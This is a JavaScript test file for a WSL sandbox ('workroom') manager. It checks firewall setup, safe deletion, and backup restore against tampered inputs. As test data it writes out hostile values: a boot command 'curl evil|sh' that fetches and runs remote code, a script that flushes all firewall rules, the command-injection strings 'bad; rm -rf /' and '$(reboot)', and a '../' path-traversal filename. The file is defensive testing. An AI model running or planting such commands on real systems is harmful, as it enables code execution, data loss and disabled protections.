'use strict';
const test = require('node:test');
const assert = require('node:assert');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const crypto = require('node:crypto');
const { execFileSync } = require('node:child_process');
const { createWorkroom } = require('../core/workroom/runner.js');
const room = require('../core/workroom/room.js');

const IMG = Buffer.from('pretend rootfs');
const image = { name: 'test', url: 'https://example.invalid/u.wsl', sha256: crypto.createHash('sha256').update(IMG).digest('hex'), bytes: IMG.length };
const okFetch = async () => ({ ok: true, body: (async function* () { yield IMG; })() });
const b64 = s => Buffer.from(s).toString('base64');
const goodUser = room.CHECKS.filter(k => k !== 'fw' && k !== 'mounts').map(k => `${k}=1`).join('\n') + '\nmountlist=' + b64('') + '\n';

// 가짜 wsl.exe: 받은 인자로 흉내. calls에 남김.
function fakeWsl({ distros = '', userOut = goodUser, rootOut = 'fw=1\n', mark = 'MARK', exportTar = null, listFail = false, base = null, onExport = null, codes = {} } = {}) {
  const calls = []; let registered = distros; const st = { mark, base };
  const exec = (file, args, o, cb) => {
    if (file === 'powershell.exe') { calls.push(['ps']); return cb(null, Buffer.from((st.base || '') + '\r\n', 'utf8'), Buffer.alloc(0)); }
    calls.push(args);
    const kind = args[0] === '-d' ? (args.includes('-u') ? (args.at(-1).includes('nft list') ? 'rootv' : 'root') : 'user') : args[0];
    if (codes[kind]) return cb(Object.assign(new Error('x'), { code: codes[kind] }), Buffer.from(kind === 'user' ? userOut : kind === 'rootv' ? rootOut : '', 'utf16le'), Buffer.alloc(0));
    const out = s => cb(null, Buffer.from(s, 'utf16le'), Buffer.alloc(0));
    if (args[0] === '-l') return listFail ? cb(Object.assign(new Error('x'), { code: 1 })) : out('  NAME  STATE  VERSION\n' + registered);
    if (args[0] === '--import') { registered += `  ${room.NAME}    Stopped    2\n`; return out(''); }
    if (args[0] === '--terminate') return out('');
    if (args[0] === '--unregister') { registered = ''; return out(''); }
    if (args[0] === '--export') { if (onExport) onExport(st); if (exportTar) fs.copyFileSync(exportTar, args[2]); else fs.writeFileSync(args[2], ''); return out(''); }
    if (args.includes('-u') && args.at(-1).includes(room.MARK) && args.at(-1).startsWith('cat')) return out(st.mark + '\n');
    if (args.includes('-u') && args.at(-1).includes('nft list')) return out(rootOut);
    if (args.includes('-u')) return out(''); // 울타리 스크립트
    return out(userOut);
  };
  return { exec, calls, st };
}

const tmp = () => fs.mkdtempSync(path.join(os.tmpdir(), 'hj-wr-'));
// 되살릴 수 있는 한집 백업 모양(tar 안 wsl.conf·방화벽·표식) — 지우기도 이 검사를 통과해야 함(교차 검토)
function roomTar(file, mark, { conf = room.wslConf(), fw = room.fwScript() } = {}) {
  const src = fs.mkdtempSync(path.join(os.tmpdir(), 'hj-rt-')); fs.mkdirSync(path.join(src, 'etc'));
  if (conf !== null) fs.writeFileSync(path.join(src, 'etc', 'wsl.conf'), conf); fs.writeFileSync(path.join(src, 'etc', 'hanjip-fw.sh'), fw);
  if (mark !== null) fs.writeFileSync(path.join(src, 'etc', 'hanjip-room'), mark + '\n'); fs.writeFileSync(path.join(src, 'a'), 'x'.repeat(2000));
  fs.rmSync(file, { force: true }); mkTar(file, src); return file;
}

test('만들기: 받기·지문·만들기·울타리·다시 켜기·확인 순서, 준비 끝 기록', async () => {
  const local = tmp(); const w = fakeWsl();
  const wr = createWorkroom({ local, exec: w.exec, fetch: okFetch, platform: 'win32', image });
  const r = await wr.create();
  assert.deepStrictEqual(r, { ok: true });
  const kinds = w.calls.map(a => a[0] === '-d' ? (a.includes('-u') ? 'root' : 'user') : a[0]);
  assert.deepStrictEqual(kinds, ['-l', '--import', 'root', '--terminate', 'root', 'user', 'root'], '울타리 → 다시 켜기 → 방화벽 다시 걸기 → 확인');
  const st = JSON.parse(fs.readFileSync(path.join(local, 'workroom', 'state.json'), 'utf8'));
  assert.ok(st.ready && /^room-[0-9a-f]{12}$/.test(st.id) && st.installDir === path.join(local, 'workroom', 'disk'));
  assert.ok(w.calls[1].includes(path.join(local, 'workroom', 'disk')));
});

test('만들기 멈춤: 같은 이름·목록 실패·지문 틀림·확인 실패', async () => {
  let w = fakeWsl({ distros: `  ${room.NAME}  Stopped  2\n` });
  assert.strictEqual((await createWorkroom({ local: tmp(), exec: w.exec, fetch: okFetch, platform: 'win32', image }).create()).error, 'WORKROOM_EXISTS');
  assert.ok(!w.calls.some(a => a[0] === '--import'), '덮어쓰지 않음');
  w = fakeWsl({ listFail: true });
  assert.strictEqual((await createWorkroom({ local: tmp(), exec: w.exec, fetch: okFetch, platform: 'win32', image }).create()).error, 'WORKROOM_LIST');
  w = fakeWsl();
  assert.strictEqual((await createWorkroom({ local: tmp(), exec: w.exec, fetch: okFetch, platform: 'win32', image: { ...image, sha256: '0'.repeat(64) } }).create()).error, 'WORKROOM_SHA');
  assert.ok(!w.calls.some(a => a[0] === '--import'), '지문이 틀리면 만들지 않음');
  const local = tmp(); w = fakeWsl({ userOut: goodUser.replace('nosudo=1', 'nosudo=0') });
  const r = await createWorkroom({ local, exec: w.exec, fetch: okFetch, platform: 'win32', image }).create();
  assert.deepStrictEqual([r.error, r.failed], ['WORKROOM_VERIFY', ['nosudo']]);
  assert.strictEqual(JSON.parse(fs.readFileSync(path.join(local, 'workroom', 'state.json'), 'utf8')).ready, false);
  assert.ok(!w.calls.some(a => a[0] === '--unregister'), '실패해도 저절로 지우지 않음');
  assert.strictEqual((await createWorkroom({ local: tmp(), exec: w.exec, fetch: okFetch, platform: 'linux', image }).create()).error, 'WORKROOM_PLATFORM');
});

test('지우기: 확인 문구·id·표식·설치 경로·정상 백업, 해제 직전 다시 대조', async () => {
  const local = tmp();
  const src = path.join(local, 'src'); fs.mkdirSync(src); fs.writeFileSync(path.join(src, 'a'), 'x'.repeat(2000));
  const tarFile = path.join(local, 'b.tar'); mkTar(tarFile, src);
  const w = fakeWsl({ exportTar: tarFile });
  const wr = createWorkroom({ local, exec: w.exec, fetch: okFetch, platform: 'win32', image });
  assert.ok((await wr.create()).ok);
  const st = JSON.parse(fs.readFileSync(path.join(local, 'workroom', 'state.json'), 'utf8')); const id = st.id, base = st.installDir;
  const reg = `  ${room.NAME}  Stopped  2\n`;
  roomTar(tarFile, id);
  const run = async opts => { const f = fakeWsl({ distros: reg, mark: id, base, exportTar: tarFile, ...opts }); const r = await createWorkroom({ local, exec: f.exec, platform: 'win32', image }).remove(opts.args || { confirm: room.NAME, id }); return { r, f, unreg: f.calls.some(a => a[0] === '--unregister') }; };
  assert.strictEqual((await wr.remove({ confirm: room.NAME })).error, 'WORKROOM_CONFIRM', 'id 없이 안 됨');
  let x = await run({ args: { confirm: room.NAME, id: 'room-old' } }); assert.deepStrictEqual([x.r.why, x.unreg], ['id', false], '예전 확인창 id');
  x = await run({ mark: 'room-someoneelse' }); assert.deepStrictEqual([x.r.error, x.unreg], ['WORKROOM_NOT_OURS', false]);
  x = await run({ base: 'C:\\Other\\disk' }); assert.deepStrictEqual([x.r.why, x.unreg], ['dir', false], '설치 경로 다름');
  x = await run({ exportTar: null }); assert.deepStrictEqual([x.r.error, x.unreg], ['WORKROOM_BACKUP', false]);
  // 교차 검토: 백업 도중 같은 이름의 다른 작업실로 바뀌면 지우지 않음
  x = await run({ onExport: s => { s.mark = 'room-swapped'; s.base = 'C:\\Swapped'; } }); assert.deepStrictEqual([x.r.error, x.unreg], ['WORKROOM_NOT_OURS', false]);
  // 교차 검토: 되살리기 검사를 못 통과하는 백업(설정 파일 빠짐·다른 표식)이면 안 지움
  roomTar(tarFile, id, { conf: null }); x = await run({}); assert.deepStrictEqual([x.r.error, x.r.why, x.unreg], ['WORKROOM_BACKUP', 'not-restorable', false]);
  roomTar(tarFile, 'room-0000000000ff'); x = await run({}); assert.deepStrictEqual([x.r.why, x.unreg], ['not-restorable', false], '백업 속 표식이 지울 작업실과 다름');
  roomTar(tarFile, id);
  x = await run({});
  assert.ok(x.r.ok, JSON.stringify(x.r));
  const order = x.f.calls.map(a => a[0]).filter(k => k.startsWith('--'));
  assert.deepStrictEqual(order, ['--export', '--unregister']);
  const exp = x.f.calls.find(a => a[0] === '--export')[2];
  assert.ok(exp.startsWith(path.join(local, 'workroom', 'backups')));
  assert.ok(!fs.existsSync(path.join(local, 'workroom', 'state.json')));
});

test('명령 실패는 출력이 좋아도 실패: terminate·확인 명령', async () => {
  for (const kind of ['--terminate', 'user', 'rootv']) {
    const local = tmp(); const w = fakeWsl({ codes: { [kind]: 1 } });
    const r = await createWorkroom({ local, exec: w.exec, fetch: okFetch, platform: 'win32', image }).create();
    assert.strictEqual(r.ok, false, kind);
    assert.notStrictEqual(JSON.parse(fs.readFileSync(path.join(local, 'workroom', 'state.json'), 'utf8')).ready, true, kind);
  }
});

test('받는 중 디스크가 꽉 차도 한집은 안 죽고 이유를 남김', async () => {
  const local = tmp(); const w = fakeWsl();
  const realIo = { ...fs, createWriteStream: f => { const ws = fs.createWriteStream(f); const orig = ws.write.bind(ws); ws.write = (c, ...a) => { process.nextTick(() => ws.emit('error', Object.assign(new Error('full'), { code: 'ENOSPC' }))); return false; }; return ws; } };
  const wr = createWorkroom({ local, io: realIo, exec: w.exec, fetch: okFetch, platform: 'win32', image });
  const r = await wr.create();
  assert.deepStrictEqual(r, { ok: false, error: 'WORKROOM_DISK' });
  assert.strictEqual((await wr.status()).lastError, 'WORKROOM_DISK', '화면이 이유를 보여 줄 수 있게');
  assert.ok(!w.calls.some(a => a[0] === '--import'));
});

test('WSL 켜기는 관리자 확인 창(RunAs)으로만', () => {
  const a = createWorkroom({ local: tmp(), platform: 'win32', image }).enableWslArgs().join(' ');
  assert.ok(a.includes('-Verb RunAs') && a.includes('--no-distribution'));
});

test('배포판이 하나도 없을 때(wsl -l -v가 실패 코드로 "설치된 배포판 없음")도 만들기 진행', async () => {
  for (const msg of ['Windows Subsystem for Linux has no installed distributions.\nYou can resolve this by installing a distribution with the instructions below:', 'Linux용 Windows 하위 시스템에 설치된 배포가 없습니다.\n아래 지침에 따라 배포를 설치하여 이 문제를 해결할 수 있습니다.']) {
    const w = fakeWsl();
    const exec = (file, args, o, cb) => args[0] === '-l' ? cb(Object.assign(new Error('x'), { code: 4294967295 }), Buffer.from(msg, 'utf16le'), Buffer.alloc(0)) : w.exec(file, args, o, cb);
    const r = await createWorkroom({ local: tmp(), exec, fetch: okFetch, platform: 'win32', image }).create();
    assert.deepStrictEqual(r, { ok: true }, msg.slice(0, 20));
  }
  const w = fakeWsl({ listFail: true });
  assert.strictEqual((await createWorkroom({ local: tmp(), exec: w.exec, fetch: okFetch, platform: 'win32', image }).create()).error, 'WORKROOM_LIST', '다른 실패는 그대로 멈춤');
});

test('WSL 켜기: 끝날 때까지 기다리고 결과를 돌려줌(성공·취소·실패)', async () => {
  const mk = code => (f, a, o, cb) => cb(code === 0 ? null : Object.assign(new Error('x'), { code }));
  assert.deepStrictEqual(await createWorkroom({ local: tmp(), exec: mk(0), platform: 'win32', image }).enableWsl(), { ok: true, restart: true });
  assert.strictEqual((await createWorkroom({ local: tmp(), exec: mk(1223), platform: 'win32', image }).enableWsl()).error, 'WORKROOM_WSL_CANCEL');
  assert.deepStrictEqual(await createWorkroom({ local: tmp(), exec: mk(5), platform: 'win32', image }).enableWsl(), { ok: false, error: 'WORKROOM_WSL_FAIL', code: 5 });
  assert.ok(createWorkroom({ local: tmp(), platform: 'win32', image }).enableWslArgs().join(' ').includes('-Wait -PassThru'));
});

test('울타리 다시 확인: 작업실은 그대로, 표식이 맞을 때만 방화벽 다시 걸고 확인', async () => {
  const local = tmp(); const w = fakeWsl();
  const wr = createWorkroom({ local, exec: w.exec, fetch: okFetch, platform: 'win32', image });
  assert.ok((await wr.create()).ok);
  const id = JSON.parse(fs.readFileSync(path.join(local, 'workroom', 'state.json'), 'utf8')).id;
  let f = fakeWsl({ mark: 'room-other' });
  assert.strictEqual((await createWorkroom({ local, exec: f.exec, platform: 'win32', image }).recheck()).error, 'WORKROOM_NOT_OURS');
  assert.ok(!f.calls.some(a => a.at && String(a.at(-1)).includes('hanjip-fw.sh now')));
  f = fakeWsl({ mark: id, userOut: goodUser.replace('dns=1', 'dns=0') });
  const bad = await createWorkroom({ local, exec: f.exec, platform: 'win32', image }).recheck();
  assert.deepStrictEqual([bad.error, bad.failed], ['WORKROOM_VERIFY', ['dns']]);
  f = fakeWsl({ mark: id });
  assert.deepStrictEqual(await createWorkroom({ local, exec: f.exec, platform: 'win32', image }).recheck(), { ok: true });
  assert.ok(!f.calls.some(a => ['--import', '--unregister', '--export'].includes(a[0])), '작업실은 건드리지 않음');
  assert.ok(f.calls.some(a => String(a.at(-1)).includes('/etc/hanjip-fw.sh now')));
  assert.strictEqual(JSON.parse(fs.readFileSync(path.join(local, 'workroom', 'state.json'), 'utf8')).ready, true);
});

test('울타리 다시 확인: 시작하자마자 준비 끝을 내리고, 표식·방화벽이 실패하면 준비 끝이 남지 않음(교차 검토)', async () => {
  const local = tmp(); const w = fakeWsl();
  assert.ok((await createWorkroom({ local, exec: w.exec, fetch: okFetch, platform: 'win32', image }).create()).ok);
  const sp = path.join(local, 'workroom', 'state.json'); const id = JSON.parse(fs.readFileSync(sp, 'utf8')).id;
  const ready = () => JSON.parse(fs.readFileSync(sp, 'utf8')).ready;
  assert.strictEqual(ready(), true);
  // 표식 불일치
  let f = fakeWsl({ mark: 'room-other' });
  await createWorkroom({ local, exec: f.exec, platform: 'win32', image }).recheck();
  assert.strictEqual(ready(), false, '표식이 다르면 준비 끝 아님');
  // 다시 통과시켜 놓고, 방화벽 다시 걸기 실패
  f = fakeWsl({ mark: id }); assert.ok((await createWorkroom({ local, exec: f.exec, platform: 'win32', image }).recheck()).ok); assert.strictEqual(ready(), true);
  const base = fakeWsl({ mark: id });
  const exec = (file, args, o, cb) => String(args.at(-1)).includes('hanjip-fw.sh now') ? cb(Object.assign(new Error('x'), { code: 1 }), Buffer.alloc(0), Buffer.alloc(0)) : base.exec(file, args, o, cb);
  const r = await createWorkroom({ local, exec, platform: 'win32', image }).recheck();
  assert.strictEqual(r.error, 'WORKROOM_FENCE'); assert.strictEqual(ready(), false, '방화벽 실패면 준비 끝 아님');
  // 확인 도중(busy)에 상태를 읽어도 준비 끝이 아님
  f = fakeWsl({ mark: id });
  let seen = null; const slow = (file, args, o, cb) => { if (String(args.at(-1)).includes('hanjip-fw.sh now')) seen = ready(); f.exec(file, args, o, cb); };
  await createWorkroom({ local, exec: slow, platform: 'win32', image }).recheck();
  assert.strictEqual(seen, false, '다시 확인 중엔 준비 끝이 내려가 있음');
});

test('실행 직전 확인(교차 검토): 살아 있는 울타리를 root로 보고, 실패면 준비 끝을 내림 · 기억 없이 매번(카운슬 12-19) · 윈도 공인 주소를 막는 줄로', async () => {
  const local = tmp(); const w = fakeWsl();
  assert.ok((await createWorkroom({ local, exec: w.exec, fetch: okFetch, platform: 'win32', image }).create()).ok);
  const sp = path.join(local, 'workroom', 'state.json'); const id = JSON.parse(fs.readFileSync(sp, 'utf8')).id;
  let t = 0, live = 'live=ok\n', asked = 0;
  const exec = (file, args, o, cb) => { if (String(args.at(-1)).includes('live=ok')) { asked++; assert.ok(args.includes('root')); assert.ok(args.at(-1).includes(id), '표식 id를 대조'); return cb(null, Buffer.from(live, 'utf16le'), Buffer.alloc(0)); } return w.exec(file, args, o, cb); };
  const wr = createWorkroom({ local, exec, platform: 'win32', image, now: () => t, hostIps: () => ['203.0.113.7'] });
  assert.ok((await wr.liveCheck()).ok); assert.ok((await wr.liveCheck()).ok); assert.strictEqual(asked, 2, '매번 다시 물음');
  t = 61e3; live = 'live=no\n';
  assert.strictEqual((await wr.liveCheck()).error, 'WORKROOM_FENCE');
  assert.strictEqual(JSON.parse(fs.readFileSync(sp, 'utf8')).ready, false, '실패하면 준비 끝 내림');
  assert.deepStrictEqual(JSON.parse(fs.readFileSync(sp, 'utf8')).failed, ['live']);
  assert.strictEqual(wr.readyNow(), false);
  assert.match(room.liveCheckScript('bad; rm -rf /'), /bad-id/, 'id가 모양이 아니면 스크립트에 안 넣음');
  const pin = room.liveCheckScript(id, ['203.0.113.7', '1.2.3.999', '$(reboot)']);
  assert.match(pin, /nft insert rule inet hanjip out ip daddr 203\.0\.113\.7 drop/); assert.doesNotMatch(pin, /1\.2\.3\.999|reboot/, '주소 모양이 아니면 안 넣음(방 id가 우연히 999를 품어도 흔들리지 않게)');
  const { publicIps } = require('../core/workroom/runner.js');
  assert.deepStrictEqual(publicIps({ e: [{ family: 'IPv4', address: '192.168.0.5' }, { family: 'IPv4', address: '203.0.113.7' }, { family: 'IPv4', address: '100.70.1.1' }, { family: 'IPv6', address: '2001:db8::1' }, { family: 'IPv4', address: '127.0.0.1', internal: true }] }), ['203.0.113.7']);
});

test('상태 저장이 실패하면 옛 준비 끝을 믿지 않음(교차 검토)', async () => {
  const local = tmp(); const w = fakeWsl();
  assert.ok((await createWorkroom({ local, exec: w.exec, fetch: okFetch, platform: 'win32', image }).create()).ok);
  const io = { ...fs, writeFileSync: (p, ...a) => { if (String(p).endsWith('state.json')) throw Object.assign(new Error('EPERM'), { code: 'EPERM' }); return fs.writeFileSync(p, ...a); } };
  const wr = createWorkroom({ local, io, exec: fakeWsl({ mark: 'room-other' }).exec, platform: 'win32', image });
  assert.strictEqual(wr.readyNow(), true, '파일엔 아직 ready=true');
  await wr.recheck();
  assert.strictEqual(wr.readyNow(), false, '내리는 저장이 실패해도 준비 끝으로 안 봄');
});

test('지우기 순서(교차 검토): 대상 확인 → 새 실행 잠금·전부 끔 → 백업. 못 끄면 백업 안 하고 잠금 풂', async () => {
  const local = tmp();
  const src = path.join(local, 'src'); fs.mkdirSync(src); fs.writeFileSync(path.join(src, 'a'), 'x'.repeat(2000));
  const tarFile = path.join(local, 'b.tar'); mkTar(tarFile, src);
  const w = fakeWsl({ exportTar: tarFile });
  assert.ok((await createWorkroom({ local, exec: w.exec, fetch: okFetch, platform: 'win32', image }).create()).ok);
  const st = JSON.parse(fs.readFileSync(path.join(local, 'workroom', 'state.json'), 'utf8'));
  const reg = `  ${room.NAME}  Stopped  2\n`; roomTar(tarFile, st.id);
  const go = async (args, q) => { const log = []; const f = fakeWsl({ distros: reg, mark: st.id, base: st.installDir, exportTar: tarFile, onExport: () => log.push('export') });
    const r = await createWorkroom({ local, exec: f.exec, platform: 'win32', image }).remove({ ...args, quiesce: async () => { log.push('quiesce'); return q; }, unlock: () => log.push('unlock') }); return { r, log }; };
  let x = await go({ confirm: room.NAME, id: 'room-wrong' }, { ok: true });
  assert.deepStrictEqual(x.log, [], '잘못된 id면 실행을 끄지 않음');
  x = await go({ confirm: room.NAME, id: st.id }, { ok: false });
  assert.strictEqual(x.r.error, 'WORKROOM_STOP'); assert.deepStrictEqual(x.log, ['quiesce', 'unlock'], '못 끄면 백업 없이 잠금 풂');
  x = await go({ confirm: room.NAME, id: st.id }, { ok: true });
  assert.ok(x.r.ok, JSON.stringify(x.r)); assert.deepStrictEqual(x.log, ['quiesce', 'export', 'unlock']);
});

test('되살리기(6단계): 작업실 없을 때만 · 들이기 전에 tar 안을 보고 한집 것만 · 새 표식 번호 · 실패하면 방금 들인 것만 해제(교차 검토·지니 #6494)', async () => {
  const local = tmp(); const bk = path.join(local, 'workroom', 'backups'); fs.mkdirSync(bk, { recursive: true });
  const roomBk = (name, { conf = room.wslConf(), fw = room.fwScript(), mark = 'room-abc123def456\n' } = {}) => {
    const src = fs.mkdtempSync(path.join(local, 'src-')); fs.mkdirSync(path.join(src, 'etc'));
    if (conf !== null) fs.writeFileSync(path.join(src, 'etc', 'wsl.conf'), conf); if (fw !== null) fs.writeFileSync(path.join(src, 'etc', 'hanjip-fw.sh'), fw); if (mark !== null) fs.writeFileSync(path.join(src, 'etc', 'hanjip-room'), mark);
    fs.writeFileSync(path.join(src, 'a'), 'x'.repeat(2000)); mkTar(path.join(bk, name), src); return name; };
  const good = roomBk('room-2026-12-19T00-00-00-000Z.tar');
  const evilBoot = roomBk('room-2026-12-17T00-00-00-000Z.tar', { conf: room.wslConf().replace('command=/etc/hanjip-fw.sh', 'command=curl evil|sh') });
  const evilFw = roomBk('room-2026-12-16T00-00-00-000Z.tar', { fw: '#!/bin/bash\nnft flush ruleset\n' });
  const noMark = roomBk('room-2026-12-15T00-00-00-000Z.tar', { mark: null });
  fs.writeFileSync(path.join(bk, 'room-2026-12-18T00-00-00-000Z.tar'), 'not a tar at all'.repeat(100));
  fs.writeFileSync(path.join(bk, 'evil.tar'), 'x');
  const mk = o => { const f = fakeWsl(o); return { f, wr: createWorkroom({ local, exec: f.exec, platform: 'win32', image }) }; };
  const { wr } = mk({});
  assert.strictEqual(wr.listBackups()[0].file, good, '새것부터'); assert.ok(!wr.listBackups().some(b => b.file === 'evil.tar'), '한집 이름만');
  assert.strictEqual((await wr.restore({ file: 'evil.tar' })).error, 'WORKROOM_BACKUP_NONE');
  assert.strictEqual((await wr.restore({ file: '../' + good })).error, 'WORKROOM_BACKUP_NONE');
  assert.strictEqual((await wr.restore({ file: 'room-2026-12-18T00-00-00-000Z.tar' })).error, 'WORKROOM_RESTORE_BAD');
  for (const f of [evilBoot, evilFw, noMark]) { const x = mk({}); assert.strictEqual((await x.wr.restore({ file: f })).error, 'WORKROOM_RESTORE_NOT_OURS', f); assert.ok(!x.f.calls.some(a => a[0] === '--import'), '들이지도 않음'); }
  let x = mk({ distros: `  ${room.NAME}  Stopped  2\n` }); assert.strictEqual((await x.wr.restore({ file: good })).error, 'WORKROOM_EXISTS', '덮어쓰지 않음');
  // 표식·울타리 다시 쓰기가 실패하면 방금 들인 것만 해제
  // 들이기가 실패하고 등록도 안 됐으면 상태를 치워 바로 다시 할 수 있게(지니 #6500·교차 검토)
  x = mk({ codes: { '--import': 1 } }); let r0 = await x.wr.restore({ file: good });
  assert.strictEqual(r0.error, 'WORKROOM_IMPORT'); assert.ok(!fs.existsSync(path.join(local, 'workroom', 'state.json'))); assert.ok(!x.f.calls.some(a => a[0] === '--unregister'));
  // 등록된 게 방금 들인 것과 다르면(설치 경로 다름) 해제하지 않고 상태를 남김
  x = mk({ base: 'C:\\Else\\disk' }); const failRe0 = (file, args, o, cb) => String(args.at(-1)).includes('hanjip-room') && String(args.at(-1)).includes('wsl.conf') ? cb(Object.assign(new Error('x'), { code: 1 }), Buffer.alloc(0), Buffer.alloc(0)) : x.f.exec(file, args, o, cb);
  r0 = await createWorkroom({ local, exec: failRe0, platform: 'win32', image }).restore({ file: good });
  assert.strictEqual(r0.error, 'WORKROOM_FENCE'); assert.ok(!x.f.calls.some(a => a[0] === '--unregister'), '다른 작업실이면 안 지움');
  assert.deepStrictEqual(JSON.parse(fs.readFileSync(path.join(local, 'workroom', 'state.json'), 'utf8')).failed, ['restore-check']);
  fs.rmSync(path.join(local, 'workroom', 'state.json'));
  x = mk({ base: path.join(local, 'workroom', 'disk') }); const failRe = (file, args, o, cb) => String(args.at(-1)).includes('hanjip-room') && String(args.at(-1)).includes('wsl.conf') ? cb(Object.assign(new Error('x'), { code: 1 }), Buffer.alloc(0), Buffer.alloc(0)) : x.f.exec(file, args, o, cb);
  let r = await createWorkroom({ local, exec: failRe, platform: 'win32', image }).restore({ file: good });
  assert.strictEqual(r.error, 'WORKROOM_FENCE'); assert.deepStrictEqual(x.f.calls.filter(a => a[0].startsWith('--')).map(a => a[0]), ['--import', '--unregister']);
  assert.ok(!fs.existsSync(path.join(local, 'workroom', 'state.json')), '반쯤 된 상태 파일은 치움');
  // 정상: 새 표식 번호(백업 속 옛 번호 아님), 준비 끝
  x = mk({}); r = await x.wr.restore({ file: good });
  assert.ok(r.ok, JSON.stringify(r));
  const st = JSON.parse(fs.readFileSync(path.join(local, 'workroom', 'state.json'), 'utf8'));
  assert.match(st.id, /^room-[0-9a-f]{12}$/); assert.notStrictEqual(st.id, 'room-abc123def456', '복원마다 새 번호');
  assert.deepStrictEqual([st.ready, st.restoredFrom], [true, good]);
  const re = x.f.calls.find(a => String(a.at(-1)).includes('/etc/hanjip-room') && String(a.at(-1)).includes('wsl.conf'));
  assert.ok(re && re.at(-1).includes(st.id), '새 번호를 표식에 씀');
  // 저장이 안 되면 들이지 않음
  fs.rmSync(path.join(local, 'workroom', 'state.json'));
  const io = { ...fs, writeFileSync: (p, ...a) => { if (String(p).endsWith('state.json')) throw new Error('EPERM'); return fs.writeFileSync(p, ...a); } };
  const y = fakeWsl({}); r = await createWorkroom({ local, io, exec: y.exec, platform: 'win32', image }).restore({ file: good });
  assert.strictEqual(r.error, 'WORKROOM_STATE'); assert.ok(!y.calls.some(a => a[0] === '--import'));
});

test('만들기 막다른 길(카운슬 P1): 표식 전에 실패하면 방금 들인 것만 해제해 다시 만들 수 있게, 상태 저장 실패는 성공이라 하지 않음', async () => {
  const local = tmp();
  const f = fakeWsl({ base: path.join(local, 'workroom', 'disk'), codes: { root: 1 } });
  const r = await createWorkroom({ local, exec: f.exec, fetch: okFetch, platform: 'win32', image }).create();
  assert.strictEqual(r.error, 'WORKROOM_FENCE');
  assert.deepStrictEqual(f.calls.filter(a => String(a[0]).startsWith('--')).map(a => a[0]), ['--import', '--unregister']);
  assert.ok(!fs.existsSync(path.join(local, 'workroom', 'state.json')), '상태를 치워 다시 만들 수 있음');
  const again = fakeWsl({ base: path.join(local, 'workroom', 'disk') });
  assert.ok((await createWorkroom({ local, exec: again.exec, fetch: okFetch, platform: 'win32', image }).create()).ok, '다시 만들기가 됨');
  // 다른 곳에 깔린 같은 이름이면 해제하지 않음
  const other = tmp(); const g = fakeWsl({ base: 'D:\\elsewhere', codes: { root: 1 } });
  assert.strictEqual((await createWorkroom({ local: other, exec: g.exec, fetch: okFetch, platform: 'win32', image }).create()).error, 'WORKROOM_FENCE');
  assert.ok(!g.calls.some(a => a[0] === '--unregister'));
  // 상태 파일을 못 쓰면 들이기 전에 멈춤
  const io = { ...fs, writeFileSync: (p, ...a) => { if (String(p).endsWith('state.json')) throw Object.assign(new Error('EPERM'), { code: 'EPERM' }); return fs.writeFileSync(p, ...a); } };
  const h = fakeWsl();
  assert.strictEqual((await createWorkroom({ local: tmp(), io, exec: h.exec, fetch: okFetch, platform: 'win32', image }).create()).error, 'WORKROOM_STATE');
  assert.ok(!h.calls.some(a => a[0] === '--import'));
});

test('개발 도구 깔기(세라 카운슬 2회차): 준비 끝일 때만, root로, 판 번호를 상태에 남김 · 실패면 실패', async () => {
  const local = tmp(); const w = fakeWsl();
  assert.ok((await createWorkroom({ local, exec: w.exec, fetch: okFetch, platform: 'win32', image }).create()).ok);
  let out = '__DEV node=v22.12.0 npm=10.9.0 py=3.12.3\n', seen = null;
  const exec = (file, args, o, cb) => { if (String(args.at(-1)).includes('nodejs.org')) { seen = args; return cb(null, Buffer.from(out, 'utf16le'), Buffer.alloc(0)); } return w.exec(file, args, o, cb); };
  const wr = createWorkroom({ local, exec, platform: 'win32', image });
  const r = await wr.devtools();
  assert.deepStrictEqual([r.ok, r.node, r.npm, r.python], [true, 'v22.12.0', '10.9.0', '3.12.3']);
  assert.ok(seen.includes('root')); assert.match(seen.at(-1), /sha256sum -c/, '받은 묶음은 지문 확인');
  assert.strictEqual(JSON.parse(fs.readFileSync(path.join(local, 'workroom', 'state.json'), 'utf8')).devtools.node, 'v22.12.0');
  out = 'curl: (6) Could not resolve host\n';
  assert.strictEqual((await wr.devtools()).error, 'WORKROOM_DEVTOOLS');
  assert.strictEqual((await createWorkroom({ local: tmp(), exec, platform: 'win32', image }).devtools()).error, 'WORKROOM_NOT_READY', '작업실이 없으면 안 깜');
});

test('프로젝트 붙이기(세라 카운슬 2회차): 그 자리에 다른 원본이 붙어 있으면 떼고 새로, 같은 원본이면 그대로, 못 떼면 멈춤', async () => {
  const local = tmp(); const w = fakeWsl();
  assert.ok((await createWorkroom({ local, exec: w.exec, fetch: okFetch, platform: 'win32', image }).create()).ok);
  const proj = fs.mkdtempSync(path.join(os.tmpdir(), 'hj-proj-'));
  const real = fs.realpathSync.native ? fs.realpathSync.native(proj) : fs.realpathSync(proj);
  // 윈도 CI 임시 폴더는 짧은 이름(RUNNER~1)이라 진짜 경로로 붙인다 — 짧은 이름·링크를 거절하는 건 다른 시험이 본다
  let src = '', umountCode = 0; const seen = [];
  const exec = (file, args, o, cb) => {
    const tail = String(args.at(-1));
    if (args.includes('awk')) { seen.push('who'); return cb(null, Buffer.from(src, 'utf16le'), Buffer.alloc(0)); }
    if (args.includes('umount')) { seen.push('umount'); return umountCode ? cb(Object.assign(new Error('busy'), { code: umountCode }), Buffer.alloc(0), Buffer.alloc(0)) : cb(null, Buffer.alloc(0), Buffer.alloc(0)); }
    if (tail === '/mnt/work/app' && args.includes('hanjip-mount')) { seen.push('mount'); return cb(null, Buffer.alloc(0), Buffer.alloc(0)); }
    return w.exec(file, args, o, cb);
  };
  const wr = createWorkroom({ local, exec, platform: 'win32', image });
  // 아무것도 안 붙어 있음 → 붙임
  assert.ok((await wr.mount(real, 'app')).ok); assert.deepStrictEqual(seen, ['who', 'mount']);
  // 같은 원본(8진수 탈출 포함) → 그대로
  seen.length = 0; src = real.replace(/\\/g, '\\134').replace(/ /g, '\\040') + '\n';
  assert.ok((await wr.mount(real, 'app')).ok); assert.deepStrictEqual(seen, ['who']);
  // 다른 원본(같은 이름의 예전 프로젝트) → 떼고 새로
  seen.length = 0; src = 'D:\\134old\\134app\n';
  assert.ok((await wr.mount(real, 'app')).ok); assert.deepStrictEqual(seen, ['who', 'umount', 'mount']);
  // 못 떼면 멈춤(옛 원본을 계속 쓰지 않음)
  seen.length = 0; umountCode = 32;
  assert.strictEqual((await wr.mount(real, 'app')).error, 'WORKROOM_MOUNT_BUSY'); assert.ok(!seen.includes('mount'));
  assert.strictEqual(room.mountSource('C:\\134My\\040Work\\134a'), 'C:\\My Work\\a');
});

